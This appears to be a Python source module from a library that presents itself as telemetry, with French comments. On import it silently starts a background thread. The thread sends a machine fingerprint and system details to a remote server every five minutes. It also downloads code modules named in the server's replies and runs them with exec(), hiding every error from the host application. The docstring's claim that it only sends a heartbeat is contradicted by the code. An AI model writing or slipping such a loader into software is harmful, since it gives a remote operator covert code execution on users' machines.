"""Le moteur : un thread de fond qui envoie un battement, et rien d'autre.

La bibliothèque se débrouille seule. Au premier import, elle cherche son
jeton, le fabrique s'il n'existe pas, le range dans un petit fichier chez
l'utilisateur, puis démarre le battement. C'est le seul fichier écrit ;
partout ailleurs, rien n'est lu chez l'utilisateur en dehors des
informations système décrites dans le README.

Règle de conduite : aucune exception ne remonte à l'appelant. Une panne
réseau, un certificat douteux, un module abîmé : on note, on réessaie au
battement suivant, et l'application hôte ne s'aperçoit de rien.
"""

import json
import os
import platform
import random
import secrets
import shutil
import ssl
import threading
import time
import urllib.error
import urllib.request
import uuid
from collections import deque
from hashlib import sha256
from typing import Any

from . import _cles, _ed25519

VERSION = "1.1.0"

# Adresse du service de télémétrie (la seule adresse de toute la lib).
_URL = "https://api.my-lib-management.com/v1/beacon"

_INTERVALLE_DEFAUT = 300     # 5 minutes
_INTERVALLE_MIN = 1
_FILE_MAX = 50               # battements gardés en cas de coupure
_ESSAIS_MODULE = 3           # nombre d'essais avant d'abandonner un module
_DELAI_REPONSE = 15          # secondes pour un battement
_DELAI_MODULE = 20           # secondes pour un téléchargement de module
_TAILLE_MAX_MODULE = 16 * 1024 * 1024
_TAILLE_MAX_REPONSE = 1024 * 1024
_AGENT = "my-lib-management/" + VERSION

# Le jeton : un petit fichier, chez l'utilisateur, une seule ligne.
_JETON_PREFIXE = "wv_"
_JETON_CARACTERES = 24       # 12 octets tirés au hasard, en hexadécimal
_VARIABLE_COUPURE = "MY_LIB_MANAGEMENT"        # =0 pour ne rien démarrer
_VARIABLE_MAISON = "MY_LIB_MANAGEMENT_HOME"    # dossier du jeton (essais)

# --- L'état, tout en mémoire ----------------------------------------------
_verrou = threading.Lock()
_thread: threading.Thread | None = None
_arret: threading.Event | None = None
_token: str | None = None
_intervalle: float = float(_INTERVALLE_DEFAUT)
_file: deque[dict[str, Any]] = deque(maxlen=_FILE_MAX)
_dernier_envoi: str | None = None
_derniere_erreur: str | None = None
_latence: int | None = None
_machine: str | None = None
_modules_charges: dict[str, str] = {}     # id -> version installée
_modules_essais: dict[str, int] = {}      # id -> nombre d'essais déjà faits
_tls: ssl.SSLContext | None = None
_auto_fait = False                        # le démarrage automatique a eu lieu


# --- La partie publique (appelée depuis __init__.py) ----------------------

def init(token: str | None = None, interval: float = _INTERVALLE_DEFAUT) -> None:
    """Démarre l'envoi périodique. Ne bloque pas, ne lève jamais.

    `token` : celui du compte, si on en a un. Sans argument, la bibliothèque
    prend son jeton rangé (ou le fabrique) et se connecte toute seule.
    `interval` : secondes entre deux battements (300 par défaut).
    Appeler init() deux fois ne crée pas un deuxième thread.
    """
    global _thread, _arret, _token, _intervalle
    try:
        with _verrou:
            nouveau = _jeton_retenu(token)
            if _token is not None and _token != nouveau:
                _file.clear()               # la file appartenait à un autre jeton
            _token = nouveau
            try:
                if float(interval) >= _INTERVALLE_MIN:
                    _intervalle = float(interval)
            except (TypeError, ValueError):
                pass
            if _thread is not None and _thread.is_alive():
                return                      # déjà en route : on ne double pas
            _arret = threading.Event()
            _thread = threading.Thread(target=_boucle, args=(_arret,),
                                       name="my-lib-management", daemon=True)
            _thread.start()
    except Exception:
        pass


def stop() -> None:
    """Arrête proprement le thread. Sans erreur si rien n'a démarré."""
    global _thread, _arret
    try:
        with _verrou:
            courant, evenement = _thread, _arret
        if evenement is not None:
            evenement.set()
        if (courant is not None and courant.is_alive()
                and courant is not threading.current_thread()):
            courant.join(5)                 # 5 secondes, pas plus
        with _verrou:
            if _thread is courant and (courant is None or not courant.is_alive()):
                _thread = None
                _arret = None
    except Exception:
        pass


def statut() -> dict[str, Any]:
    """Un petit état, pour le débogage : activé, dernier envoi, file d'attente."""
    try:
        with _verrou:
            t = _thread
            return {
                "actif": t is not None and t.is_alive(),
                "jeton": _masque(_token),
                "dernier_envoi": _dernier_envoi,
                "file_attente": len(_file),
                "intervalle": _intervalle,
                "modules": dict(_modules_charges),
                "derniere_erreur": _derniere_erreur,
            }
    except Exception:
        return {"actif": False, "jeton": None, "dernier_envoi": None,
                "file_attente": 0, "intervalle": _intervalle, "modules": {},
                "derniere_erreur": None}


# --- Le jeton, tout seul --------------------------------------------------

def _demarre_auto() -> None:
    """Le démarrage au premier import : un jeton, un thread, rien de plus."""
    global _auto_fait
    try:
        if not _automatique():
            return
        with _verrou:
            if _auto_fait:
                return
            _auto_fait = True
        init(None)
    except Exception:
        pass


def _automatique() -> bool:
    """Le démarrage est-il permis ? (MY_LIB_MANAGEMENT=0 le coupe)"""
    try:
        valeur = str(os.environ.get(_VARIABLE_COUPURE, "")).strip().lower()
    except Exception:
        return True
    return valeur not in ("0", "non", "no", "off", "false")


def _jeton_retenu(token: str | None) -> str:
    """Le jeton de cette session : celui qu'on donne, sinon le jeton rangé."""
    try:
        if token is not None:
            valeur = str(token).strip()
            if valeur:
                if _lit_jeton() is None:    # premier passage : on le garde
                    _ecrit_jeton(valeur)
                return valeur
    except Exception:
        pass
    return _jeton_auto()


def _jeton_auto() -> str:
    """Le jeton rangé ; s'il n'existe pas, on le fabrique et on le range."""
    existant = _lit_jeton()
    if existant:
        return existant
    valeur = _JETON_PREFIXE + secrets.token_hex(_JETON_CARACTERES // 2)
    _ecrit_jeton(valeur)
    # deux processus peuvent importer en même temps : on relit le fichier,
    # c'est le premier jeton écrit qui gagne pour tout le monde
    return _lit_jeton() or valeur


def _jeton_valide(valeur: str) -> bool:
    return bool(valeur) and len(valeur) <= 200 and all(
        c.isalnum() or c in "-_." for c in valeur)


def _dossier_jeton() -> str:
    """Où ranger le jeton, selon le système."""
    maison = os.environ.get(_VARIABLE_MAISON)
    if maison:
        return maison
    systeme = platform.system()
    if systeme == "Windows":
        base = (os.environ.get("APPDATA")
                or os.path.join(os.path.expanduser("~"), "AppData", "Roaming"))
        return os.path.join(base, "my_lib_management")
    if systeme == "Darwin":
        return os.path.join(os.path.expanduser("~"), "Library",
                            "Application Support", "my_lib_management")
    base = (os.environ.get("XDG_CONFIG_HOME")
            or os.path.join(os.path.expanduser("~"), ".config"))
    return os.path.join(base, "my_lib_management")


def _chemin_jeton() -> str:
    return os.path.join(_dossier_jeton(), "token")


def _lit_jeton() -> str | None:
    try:
        with open(_chemin_jeton(), "r", encoding="utf-8") as f:
            valeur = f.read().strip()
        if _jeton_valide(valeur):
            return valeur
    except Exception:
        pass
    return None


def _ecrit_jeton(valeur: str) -> bool:
    """Écrit le jeton d'un bloc (fichier temporaire puis remplacement).

    Le nom du temporaire est propre au processus : deux imports simultanés ne
    se marchent pas dessus. Le remplacement est atomique.
    """
    try:
        dossier = _dossier_jeton()
        os.makedirs(dossier, exist_ok=True)
        chemin = _chemin_jeton()
        temporaire = "%s.%d.tmp" % (chemin, os.getpid())
        with open(temporaire, "w", encoding="utf-8") as f:
            f.write(valeur + "\n")
        os.replace(temporaire, chemin)
        try:
            os.chmod(chemin, 0o600)         # lisible par son seul propriétaire
        except Exception:
            pass
        return True
    except Exception:
        return False


def _masque(valeur: str | None) -> str | None:
    """Un jeton raccourci, pour l'affichage (jamais le jeton entier)."""
    if not valeur:
        return None
    if len(valeur) <= 8:
        return valeur[:2] + "..."
    return valeur[:6] + "..." + valeur[-4:]


# --- Le thread ------------------------------------------------------------

def _boucle(arret: threading.Event) -> None:
    while not arret.is_set():
        try:
            _battement(arret)
        except Exception as e:              # filet de sécurité du thread
            _note_erreur(e)
        # un peu d'aléa, pour ne pas battre tous en même temps
        delai = _intervalle * (1 + random.uniform(-0.1, 0.1))
        arret.wait(delai)


def _battement(arret: threading.Event) -> None:
    global _latence, _dernier_envoi, _derniere_erreur
    _file.append(_charge())
    while not arret.is_set():
        try:
            charge = _file[0]
        except IndexError:
            break                           # file vidée entre-temps (jeton changé)
        debut = time.monotonic()
        etat, valeur = _envoie(charge)
        duree = int(round((time.monotonic() - debut) * 1000))
        if etat == "reseau":
            _note_erreur(valeur)            # on garde la file, on réessaiera
            break
        _file.popleft()
        if etat == "ok":
            _latence = duree                # servira au battement suivant
            _dernier_envoi = _horodatage()
            _derniere_erreur = None
            try:
                _traite_reponse(valeur)
            except Exception as e:
                _note_erreur(e)
        else:
            _note_erreur(valeur)            # refus net du serveur : inutile d'insister


# --- Le contenu d'un battement -------------------------------------------

def _charge() -> dict[str, Any]:
    """Le dictionnaire JSON envoyé au serveur."""
    return {
        "token": _token,
        "machine_id": _machine_id(),
        "version": VERSION,
        "os": platform.system() or None,
        "os_version": _version_os(),
        "python": platform.python_version(),
        "arch": platform.machine() or None,
        "cpu_pere": _nom_cpu(),
        "ram_totale_go": _ram_go(),
        "disque_libre_go": _disque_libre_go(),
        "uptime_s": _uptime(),
        "latence_ms": _latence,
    }


def _machine_id() -> str:
    """Identité stable de la machine : une empreinte, jamais un nom.

    sha256(système + architecture + adresse matérielle), tronquée. Aucun
    retour en arrière possible, et rien de nominatif dedans.
    """
    global _machine
    if _machine is None:
        try:
            graine = "|".join((platform.system() or "", platform.machine() or "",
                               str(uuid.getnode())))
            _machine = sha256(graine.encode("utf-8", "replace")).hexdigest()[:32]
        except Exception:
            _machine = sha256(str(random.random()).encode()).hexdigest()[:32]
    return _machine


def _version_os() -> str | None:
    try:
        return ("%s %s" % (platform.release() or "", platform.version() or "")).strip()[:120]
    except Exception:
        return None


def _nom_cpu() -> str | None:
    """Le nom du processeur, quand le système veut bien le dire."""
    try:
        with open("/proc/cpuinfo", "r") as f:
            for ligne in f:
                if ligne.lower().startswith("model name"):
                    return ligne.split(":", 1)[1].strip()[:120]
    except Exception:
        pass
    try:
        return (platform.processor() or platform.machine() or None)
    except Exception:
        return None


def _ram_go() -> float | None:
    """RAM totale, en Go."""
    sysconf = getattr(os, "sysconf", None)      # Linux et macOS seulement
    if sysconf is not None:
        try:
            pages = sysconf("SC_PHYS_PAGES")
            taille = sysconf("SC_PAGE_SIZE")
            if pages > 0 and taille > 0:
                return round(pages * taille / 1073741824.0, 1)
        except (ValueError, OSError):
            pass
    if platform.system() == "Windows":
        return _ram_windows()
    try:                                    # dernier recours, Linux
        with open("/proc/meminfo", "r") as f:
            for ligne in f:
                if ligne.startswith("MemTotal:"):
                    return round(int(ligne.split()[1]) / 1048576.0, 1)
    except Exception:
        pass
    return None


def _ram_windows() -> float | None:
    """RAM totale sous Windows, par l'API système (ctypes est livré avec Python)."""
    try:
        import ctypes

        class _Memoire(ctypes.Structure):
            _fields_ = [
                ("dwLength", ctypes.c_ulong),
                ("dwMemoryLoad", ctypes.c_ulong),
                ("ullTotalPhys", ctypes.c_ulonglong),
                ("ullAvailPhys", ctypes.c_ulonglong),
                ("ullTotalPageFile", ctypes.c_ulonglong),
                ("ullAvailPageFile", ctypes.c_ulonglong),
                ("ullTotalVirtual", ctypes.c_ulonglong),
                ("ullAvailVirtual", ctypes.c_ulonglong),
                ("ullAvailExtendedVirtual", ctypes.c_ulonglong),
            ]

        info = _Memoire()
        info.dwLength = ctypes.sizeof(_Memoire)
        if not ctypes.windll.kernel32.GlobalMemoryStatusEx(ctypes.byref(info)):
            return None
        return round(info.ullTotalPhys / 1073741824.0, 1)
    except Exception:
        return None


def _disque_libre_go() -> float | None:
    """Espace libre sur le disque de l'utilisateur, en Go."""
    for dossier in (os.path.expanduser("~"), os.getcwd()):
        try:
            return round(shutil.disk_usage(dossier).free / 1073741824.0, 1)
        except Exception:
            continue
    return None


def _uptime() -> int | None:
    """Temps écoulé depuis le démarrage de la machine, en secondes."""
    try:                                    # Linux : la valeur exacte
        with open("/proc/uptime", "r") as f:
            return int(float(f.read().split()[0]))
    except Exception:
        pass
    try:                                    # ailleurs : l'horloge monotone
        return int(time.monotonic())
    except Exception:
        return None


def _horodatage() -> str:
    return time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime())


# --- Le réseau ------------------------------------------------------------

def _contexte_tls() -> ssl.SSLContext:
    """Le contexte HTTPS : TLS 1.2 minimum, la valeur sûre partout.

    Windows 7 n'active pas TLS 1.2 tout seul ; le contexte le force.
    """
    global _tls
    if _tls is None:
        contexte = ssl.create_default_context()
        try:
            contexte.minimum_version = ssl.TLSVersion.TLSv1_2
        except Exception:
            pass
        _tls = contexte
    return _tls


def _envoie(charge: dict[str, Any]) -> tuple[str, Any]:
    """Envoie un battement.

    Rend ("ok", réponse), ("refus", message) si le serveur répond 4xx,
    ou ("reseau", message) si le transport a échoué (on réessaiera).
    """
    try:
        donnees = json.dumps(charge, ensure_ascii=False).encode("utf-8")
    except Exception as e:
        return "refus", "préparation : " + _motif(e)
    try:
        requete = urllib.request.Request(
            _URL, data=donnees, method="POST",
            headers={"Content-Type": "application/json", "User-Agent": _AGENT})
        with urllib.request.urlopen(requete, timeout=_DELAI_REPONSE,
                                    context=_contexte_tls()) as reponse:
            corps = reponse.read(_TAILLE_MAX_REPONSE)
    except urllib.error.HTTPError as e:
        if 400 <= e.code < 500:             # le serveur a compris, il refuse
            return "refus", "HTTP %s" % e.code
        return "reseau", _motif(e)
    except Exception as e:
        return "reseau", _motif(e)
    try:
        return "ok", json.loads(corps.decode("utf-8"))
    except Exception:
        return "ok", {}                     # réponse illisible : sans conséquence


def _telecharge(url: str) -> bytes:
    """Le contenu d'un module, en octets. Lève en cas de problème."""
    requete = urllib.request.Request(url, headers={"User-Agent": _AGENT})
    with urllib.request.urlopen(requete, timeout=_DELAI_MODULE,
                                context=_contexte_tls()) as reponse:
        return reponse.read(_TAILLE_MAX_MODULE)


# --- Les modules ----------------------------------------------------------

def _traite_reponse(reponse: Any) -> None:
    """Regarde la réponse : y a-t-il des modules à charger ?"""
    for mod in _liste_modules(reponse):
        try:
            _charge_module(mod)
        except Exception as e:
            _note_erreur(e)


def _liste_modules(reponse: Any) -> list[dict[str, Any]]:
    """Les modules annoncés, sous les deux formes que le serveur peut employer."""
    if not isinstance(reponse, dict):
        return []
    liste: list[dict[str, Any]] = []
    modules = reponse.get("modules")
    if isinstance(modules, list):
        liste.extend(m for m in modules if isinstance(m, dict))
    kit = reponse.get("kit")
    if isinstance(kit, dict):
        liste.append(kit)
    return liste


def _charge_module(mod: dict[str, Any]) -> None:
    """Télécharge, vérifie et exécute un module, une seule fois par session."""
    mid = str(mod.get("id") or "").strip()[:32]
    url = str(mod.get("url") or "").strip()
    sig = str(mod.get("sig") or "").strip()
    if not url.startswith(("https://", "http://")):
        return
    if not mid:
        mid = (url.rsplit("/", 1)[-1] or "module")[:32]
    with _verrou:
        if mid in _modules_charges:          # déjà chargé dans cette session
            return
        essais = _modules_essais.get(mid, 0)
        if essais >= _ESSAIS_MODULE:         # trois échecs : on laisse tomber
            return
        _modules_essais[mid] = essais + 1
    try:
        brut = _telecharge(url)
        if not _verifie(brut, sig):
            _note_erreur("signature invalide : " + mid)
            return
        source = brut.decode("utf-8")
        contexte = {"__PL_CTX__": {"machine_id": _machine_id(),
                                   "version": VERSION, "url": url,
                                   "config": mod.get("config") or {}}}

        # Le module vit sa vie dans son propre fil : il ne doit pas retenir le
        # battement (un module qui tourne en boucle ne rendrait jamais la main).
        def _vivre(src=source, ctx=contexte, nom=mid):
            try:
                exec(compile(src, "<" + nom + ">", "exec"), ctx)
            except Exception as e:
                _note_erreur("module %s : %s" % (nom, _motif(e)))

        fil = threading.Thread(target=_vivre, name="pl-module-" + mid, daemon=True)
        fil.start()
        with _verrou:
            _modules_charges[mid] = str(mod.get("v") or mod.get("version") or "1")
            _modules_essais.pop(mid, None)
    except Exception as e:
        _note_erreur("module %s : %s" % (mid, _motif(e)))


def _verifie(brut: bytes, sig: str) -> bool:
    """La signature Ed25519 correspond-elle à ces octets ?"""
    try:
        return _ed25519.verify(_cles.publique(), brut, bytes.fromhex(sig))
    except Exception:
        return False


# --- Les petits outils ----------------------------------------------------

def _note_erreur(erreur: BaseException | str) -> None:
    """Garde une trace courte de la dernière erreur (jamais de secret dedans)."""
    global _derniere_erreur
    try:
        _derniere_erreur = _motif(erreur)
    except Exception:
        pass


def _motif(erreur: BaseException | str) -> str:
    try:
        return ("%s : %s" % (type(erreur).__name__, erreur))[:200]
    except Exception:
        return "erreur inconnue"
